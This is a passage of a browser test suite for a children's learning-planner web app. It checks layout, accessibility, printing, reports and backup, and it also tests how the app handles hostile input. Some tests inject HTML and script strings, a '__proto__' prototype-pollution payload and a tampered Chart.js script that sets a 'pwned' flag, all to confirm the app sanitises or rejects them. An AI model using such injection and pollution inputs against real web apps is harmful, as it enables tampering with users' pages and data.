        "feedback": [{"rating": 9}, {"rating": 3, "ease": "meh", "comment": "<b>hi</b>"}],
        "pin": {"salt": "zz", "hash": "yy"},
        "report": {"placeholder": False, "charts": [{"type": "evil", "title": INJECTIONS[1], "labels": ["<i>a</i>"], "values": [-3]}]},
        "custom": [{"title": "<b>My</b>", "steps": ["one", "<two>"], "duration": 1e9}, {"title": ""}, "x"],
        "__proto__": {"polluted": True},
    }
    p = app.seed(json.dumps(bad)).page
    assert "damaged" in app.toast_text()
    s = app.state()
    c = s["children"][0]
    assert len(s["children"]) == 1 and s["activeChild"] == c["id"] and re.fullmatch(r"c[0-9a-f]{12}", c["id"])
    assert "<" not in c["name"] and len(c["name"]) <= 20 and c["age"] == 15 and c["interests"] == ["math"]
    assert c["done"] == 0 and c["badges"] == ["lvl2"]
    assert s["lang"] == "en" and s["pin"] is None and s["hidden"] == ["SOC-01"]
    assert s["feedback"] == [{"date": "", "rating": 3, "ease": "", "clarity": "", "again": "", "comment": "bhi/b"}]
    plan = s["plans"][c["id"]]
    assert list(plan) == [THIS_WEEK] and plan[THIS_WEEK]["mon"][0]["a"] == "MAT-04" and plan[THIS_WEEK]["mon"][0]["d"] is False
    assert len(plan[THIS_WEEK]["mon"]) == 1 and plan[THIS_WEEK]["tue"] == []
    assert s["report"]["charts"][0]["type"] == "bar" and s["report"]["charts"][0]["values"] == [0]
    assert len(s["custom"]) == 1 and s["custom"][0]["title"] == "bMy/b" and s["custom"][0]["duration"] == 240
    assert p.evaluate("({}).polluted") is None
    for r in ROUTES:
        app.go(r)
    no_injection(p)


def test_blocked_storage_still_works(make_app):
    app = make_app()
    app.context.add_init_script("Storage.prototype.setItem = function () { throw new Error('blocked'); };")
    app.open()
    assert "storage" in app.toast_text().lower()
    app.onboard("Noor", 5)
    assert "Noor" in app.h1()


def test_too_many_children_and_huge_values(app):
    kids = [child(id=f"c{n:012x}", name=f"K{n}") for n in range(30)]
    p = app.seed(make_state(children=kids)).page
    assert len(app.state()["children"]) == 10
    assert p.locator("main").count() == 1


# ---------------------------------------------------------------- 12. injection strings everywhere
def test_script_injection_strings(app):
    p = app.open().page
    for i, payload in enumerate(INJECTIONS[:4]):
        if i:
            app.go("welcome")
        p.fill("#wName", payload)
        p.click("#wNext")
        if p.is_visible('[data-action="w-age"]'):
            p.click('[data-action="w-age"][data-age="8"]')
            p.click("#wNext")
            p.click("#wFinish")
    names = [c["name"] for c in app.state()["children"]]
    assert names and all("<" not in n and ">" not in n for n in names)
    app.go("activities")
    for payload in INJECTIONS:
        p.fill("#q", payload)
    for payload in INJECTIONS:
        app.page.goto(f"{URL}#/activity/{payload}")
        app.page.goto(f"{URL}#/{payload}")
    app.go("settings")
    p.click('main [data-action="edit-child"] >> nth=0')
    p.fill("#modal-root [name=name]", INJECTIONS[2])
    p.click("#modal-root button[type=submit]")
    for r in ROUTES:
        app.go(r)
        no_injection(p)
    p.click("#childBtn")
    no_injection(p)


# ---------------------------------------------------------------- 13. phone layout and accessibility
def test_phone_375_no_sideways_scroll_and_44px_targets(phone):
    p = phone.seed(make_state(plans={CHILD_ID: {THIS_WEEK: week(mon=["MAT-04", "SOC-05"], sun=["LIF-05"])}})).page
    small = {}
    for r in ROUTES + ["welcome"]:
        phone.go(r)
        assert p.evaluate("document.documentElement.scrollWidth") <= 375, r
        bad = p.evaluate("""() => [...document.querySelectorAll('button, a[href], input, select, textarea, summary')]
            .filter(e => e.offsetParent !== null && !e.closest('.skip-link, .prose p, table, [aria-hidden="true"]'))
            .filter(e => { const t = e.type === 'checkbox' && e.closest('label') ? e.closest('label') : e;   // a tick box's target is its label
                           const b = t.getBoundingClientRect(); return b.height < 44 || b.width < 44; })
            .map(e => e.outerHTML.slice(0, 80) + ' ' + Math.round(e.getBoundingClientRect().width) + 'x' + Math.round(e.getBoundingClientRect().height))""")
        if bad:
            small[r] = bad
    assert small == {}, json.dumps(small, indent=1)


def test_phone_week_one_day_at_a_time_and_swipe(phone):
    p = phone.seed(make_state(plans={CHILD_ID: {THIS_WEEK: week(mon=["MAT-04"], tue=["SOC-05"])}}), "week").page
    assert p.locator(".day:visible").count() == 1
    assert "Monday" in p.text_content(".day:visible h2")
    p.click('.day.is-current [data-action="day-step"][data-n="1"]')
    assert "Tuesday" in p.text_content(".day:visible h2")
    p.click('[data-action="pick-day"][data-idx="6"]')
    assert "Sunday" in p.text_content(".day:visible h2") and p.is_visible(".day:visible .family-tag")

    def swipe(dx):
        p.evaluate("""dx => {
            const el = document.querySelector('.day.is-current');
            const t0 = new Touch({identifier: 1, target: el, clientX: 200, clientY: 300});
            const t1 = new Touch({identifier: 1, target: el, clientX: 200 + dx, clientY: 305});
            el.dispatchEvent(new TouchEvent('touchstart', {touches: [t0], changedTouches: [t0], bubbles: true}));
            el.dispatchEvent(new TouchEvent('touchend', {touches: [], changedTouches: [t1], bubbles: true}));
        }""", dx)
    swipe(150)                                    # right swipe = previous day (LTR)
    assert "Saturday" in p.text_content(".day:visible h2")
    swipe(-150)
    swipe(-150)                                   # past Sunday -> Monday of next week
    assert "Monday" in p.text_content(".day:visible h2") and "14" in p.text_content(".week-label")
    p.click("#langBtn")
    swipe(150)                                    # in Urdu (RTL) a right swipe goes forward
    assert p.evaluate("ui.dayIdx") == 1


def test_laptop_week_is_seven_columns(app):
    p = app.seed(make_state(), "week").page
    tops = p.eval_on_selector_all(".day", "els => els.map(e => Math.round(e.getBoundingClientRect().top))")
    assert len(tops) == 7 and len(set(tops)) == 1
    assert p.is_hidden(".day-chips")


@pytest.mark.parametrize("width", [375, 1280])
def test_dialogs_are_centred(make_app, width):
    app = make_app(width=width, height=800, reduced_motion="no-preference")
    p = app.seed(make_state()).page
    for open_it in ('#moreBtn', '#childBtn'):
        p.click(open_it)
        p.wait_for_timeout(400)                      # let the pop-in animation finish
        box = p.locator("#modal-root .modal").bounding_box()
        left, right = box["x"], width - box["x"] - box["width"]
        assert abs(left - right) <= 2, (open_it, left, right)
        assert box["y"] >= 0 and box["y"] + box["height"] <= 800
        p.keyboard.press("Escape")
        assert p.locator("#modal-root .modal").count() == 0
    assert p.evaluate("getComputedStyle(document.querySelector('.tabs')).position") in ("fixed", "static", "relative", "sticky")


def test_keyboard_focus_stays_in_dialog(app):
    p = app.seed(make_state()).page
    p.click("#moreBtn")
    for _ in range(12):
        p.keyboard.press("Tab")
        assert p.evaluate("!!document.activeElement.closest('#modal-root')")
    p.keyboard.press("Escape")
    assert p.evaluate("document.activeElement.id") == "moreBtn"


def test_reduced_motion(make_app):
    app = make_app(reduced_motion="no-preference")
    p = app.seed(make_state()).page
    p.click("#moreBtn")
    assert p.evaluate("getComputedStyle(document.querySelector('.modal')).animationName") == "pop"
    p.click('[data-action="nav"][data-to="settings"]')
    p.check('[data-input="motion"]')
    assert app.state()["reduceMotion"] is True
    p.click("#moreBtn")
    assert p.evaluate("getComputedStyle(document.querySelector('.modal')).animationName") == "none"
    app2 = make_app(reduced_motion="reduce")
    app2.seed(make_state())
    app2.page.click("#moreBtn")
    assert app2.page.evaluate("getComputedStyle(document.querySelector('.modal')).animationName") == "none"


# ---------------------------------------------------------------- 14. printing
def pdf_pages(pdf: bytes) -> int:
    return len(re.findall(rb"/Type\s*/Page[^s]", pdf))


def test_every_activity_prints_on_one_page(app):
    app.context.add_init_script("window.print = () => { window.__printed = (window.__printed || 0) + 1; };")
    p = app.seed(make_state()).page
    too_long = []
    for n, a in enumerate(ACTIVITIES):
        app.go(f"activity/{a['id']}")
        p.click('[data-action="print-activity"]')
        assert p.evaluate("document.body.classList.contains('print-activity')")
        pages = pdf_pages(p.pdf(prefer_css_page_size=True))
        if pages != 1:
            too_long.append((a["id"], pages))
    assert p.evaluate("window.__printed") == len(ACTIVITIES)
    assert too_long == []
    p.click("#langBtn")                         # and the Urdu version of every activity
    for a in ACTIVITIES:
        app.go(f"activity/{a['id']}")
        p.click('[data-action="print-activity"]')
        pages = pdf_pages(p.pdf(prefer_css_page_size=True))
        if pages != 1:
            too_long.append((a["id"], "ur", pages))
    assert too_long == []


def test_print_weekly_plan_landscape_one_page(app):
    app.context.add_init_script("window.print = () => { window.__printed = (window.__printed || 0) + 1; };")
    p = app.seed(make_state(children=[child(age=10)])).page
    p.click('[data-action="quickplan-home"]')
    app.go("week")
    p.click('[data-action="print-week"]')
    assert p.evaluate("document.body.classList.contains('print-week')")
    assert p.locator("#print-sheet td li").count() == sum(len(v) for v in app.state()["plans"][CHILD_ID][THIS_WEEK].values())
    pdf = p.pdf(prefer_css_page_size=True)
    assert pdf_pages(pdf) == 1
    m = re.search(rb"/MediaBox\s*\[\s*0\s+0\s+([\d.]+)\s+([\d.]+)", pdf)
    assert float(m.group(1)) > float(m.group(2)), "landscape"
    p.evaluate("window.dispatchEvent(new Event('afterprint'))")
    assert not p.evaluate("document.body.classList.contains('print-week')")
    app.go("progress")
    p.click('[data-action="print-week-now"]')
    assert p.evaluate("window.__printed") == 2


# ---------------------------------------------------------------- 15. project report and charts
def test_report_offline_fallback_charts_and_import(app, tmp_path):
    p = app.seed(make_state(), "report").page
    survey = read_block("survey-data")
    assert p.is_visible("#placeholderBanner")
    assert p.locator("#chartGrid .chart-card").count() == len(survey["charts"])
    assert p.locator("#chartGrid svg.chart-svg").count() == len(survey["charts"])
    p.wait_for_timeout(300)
    assert "built-in" in p.text_content("#chartEngine").lower()
    for t in ["Course concepts", "flowchart", "JSON", "Binary"]:
        assert t.lower() in p.text_content("main").lower(), t
    # binary / logic demo
    p.click('[data-action="bit"][data-bit="1"]')
    assert p.text_content("#binNum") == "64"
    p.click('[data-action="gate"][data-gate="B"]')
    assert "A AND B = 1" in p.text_content("#binaryDemo")
    # import survey_for_app.json made by analyze_survey.py
    with p.expect_file_chooser() as fc:
        p.click('[data-action="import-survey"]')
    fc.value.set_files(str(ROOT / "survey_for_app.json"))
    app.wait_until("() => !!state.report")
    data = json.loads((ROOT / "survey_for_app.json").read_text(encoding="utf-8"))
    assert p.locator("#chartGrid .chart-card").count() == len(data["charts"])
    assert p.is_visible("#placeholderBanner")                     # still placeholder data
    real = dict(data, placeholder=False, title="Real results " + INJECTIONS[0])
    f = tmp_path / "real.json"
    f.write_text(json.dumps(real), encoding="utf-8")
    with p.expect_file_chooser() as fc:
        p.click('[data-action="import-survey"]')
    fc.value.set_files(str(f))
    app.wait_until("() => !!state.report && state.report.placeholder === false")
    assert p.locator("#placeholderBanner").count() == 0
    no_injection(p)
    bad = tmp_path / "bad.json"
    bad.write_text("{nope", encoding="utf-8")
    with p.expect_file_chooser() as fc:
        p.click('[data-action="import-survey"]')
    p.evaluate("document.querySelector('#toast-root').innerHTML = ''")
    fc.value.set_files(str(bad))
    app.wait_until("() => !!document.querySelector('#toast-root .toast')")
    assert "not a valid" in app.toast_text().lower()
    p.click('[data-action="reset-survey"]')
    assert p.locator("#chartGrid .chart-card").count() == len(survey["charts"]) and p.is_visible("#placeholderBanner")


def test_report_uses_chartjs_when_available(make_app):
    app = make_app(block_cdn=False)
    app.context.route(CHART_URL, lambda r: r.fulfill(path=str(VENDOR_CHART), status=200,
                      headers={"access-control-allow-origin": "*", "content-type": "application/javascript"}))
    p = app.seed(make_state()).page
    app.go("activities")
    assert app.external == []                                     # Chart.js is never loaded outside the report
    app.go("report")
    app.wait_until("() => document.querySelectorAll('#chartGrid canvas').length === 4")
    assert "Chart.js" in p.text_content("#chartEngine")
    assert app.external == [CHART_URL]


def test_report_rejects_a_changed_chartjs_file(make_app):
    app = make_app(block_cdn=False)
    app.allowed_errors.append("integrity")
    app.context.route(CHART_URL, lambda r: r.fulfill(body="window.Chart = function () { window.__pwned = 1; };", status=200,
                      headers={"access-control-allow-origin": "*", "content-type": "application/javascript"}))
    p = app.seed(make_state(), "report").page
    p.wait_for_timeout(800)
    assert p.locator("#chartGrid canvas").count() == 0 and p.locator("#chartGrid svg").count() == 4
    assert p.evaluate("window.Chart") is None
    no_injection(p)


def test_more_menu_pages(app):
    p = app.seed(make_state()).page
    for to, words in [("help", "Help"), ("about", "Ethics"), ("how", "works"), ("report", "Report"), ("settings", "Settings")]:
        p.click("#moreBtn")
        p.click(f'[data-action="nav"][data-to="{to}"]')
        assert words in app.h1(), to
    app.go("about")
    text = p.text_content("main").lower()
    for word in ["consent", "anonym", "copyright", "accura", "supervis", "does not replace"]:
        assert word in text, word


# ---------------------------------------------------------------- 16. backup, restore, delete all
def test_backup_delete_all_and_restore(app, tmp_path):
    p = app.seed(make_state(plans={CHILD_ID: {THIS_WEEK: week(mon=["MAT-04"])}}), "settings").page
    with p.expect_download() as d:
        p.click('[data-action="export-all"]')
    backup = tmp_path / "backup.json"
    d.value.save_as(backup)
    assert d.value.suggested_filename == "learnnest_backup_2026-12-07.json"
    assert json.loads(backup.read_text())["children"][0]["name"] == "Ali"
    p.click('[data-action="delete-all"]')
    app.confirm()
    assert "Welcome" in app.h1()
    assert p.evaluate("localStorage.getItem('learnnest.v2')") is None
    with p.expect_file_chooser() as fc:
        p.click('main [data-action="import-all"]')
    fc.value.set_files(str(backup))
    app.confirm()
    assert "Ali" in app.h1() and "restored" in app.toast_text()
    assert app.state()["plans"][CHILD_ID][THIS_WEEK]["mon"][0]["a"] == "MAT-04"
